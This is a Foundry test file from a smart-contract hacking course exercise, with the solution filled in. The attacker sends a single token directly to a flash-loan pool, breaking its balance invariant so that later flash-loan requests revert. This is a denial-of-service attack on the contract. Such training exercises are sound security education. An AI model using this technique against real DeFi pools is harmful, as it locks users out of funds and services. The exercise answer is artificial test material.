// SCH Course Copyright Policy (C): DO-NOT-SHARE-WITH-ANYONE
// https://smartcontractshacking.com/#copyright-policy
pragma solidity ^0.8.13;

import "forge-std/Test.sol";
import "forge-std/Vm.sol";
import "../../src/dos-3/ShibaPool.sol";
import "../../src/dos-3/ShibaToken.sol";
import "../../src/dos-3/FlashLoanUser.sol";


contract TestDOS3 is Test {

    uint256 constant INITIAL_SUPPLY = 1_000_000 ether;
    uint256 constant TOKENS_IN_POOL = 100_000 ether;
    uint256 constant ATTACKER_TOKENS = 10 ether;

    address deployer = makeAddr("deployer");
    address user = makeAddr("user");
    address attacker = makeAddr("attacker");

    ShibaToken token;
    ShibaPool pool;
    FlashLoanUser userContract;

    function setUp() public {
        /** SETUP EXERCISE - DON'T CHANGE ANYTHING HERE */

        // Deploy contracts
        vm.startPrank(deployer);
        token = new ShibaToken(INITIAL_SUPPLY);
        pool = new ShibaPool(address(token));

        // Send tokens
        token.transfer(attacker, ATTACKER_TOKENS);
        token.approve(address(pool), TOKENS_IN_POOL);
        pool.depositTokens(TOKENS_IN_POOL);

        // Balances check
        assertEq(token.balanceOf(address(pool)), TOKENS_IN_POOL);
        assertEq(token.balanceOf(attacker), ATTACKER_TOKENS);

        // FlashLoan check
        vm.startPrank(user);
        userContract = new FlashLoanUser(address(pool));
        userContract.requestFlashLoan(10);
    }

    function testDosAttack() public {
        /** CODE YOUR SOLUTION HERE */
        //token.mint(address(attacker), 1);
        vm.startPrank(attacker);
        token.transfer(address(pool), 1);
        vm.stopPrank();



        /** SUCCESS CONDITIONS */
        
        vm.startPrank(user);
        vm.expectRevert();
        userContract.requestFlashLoan(10);
    }
}
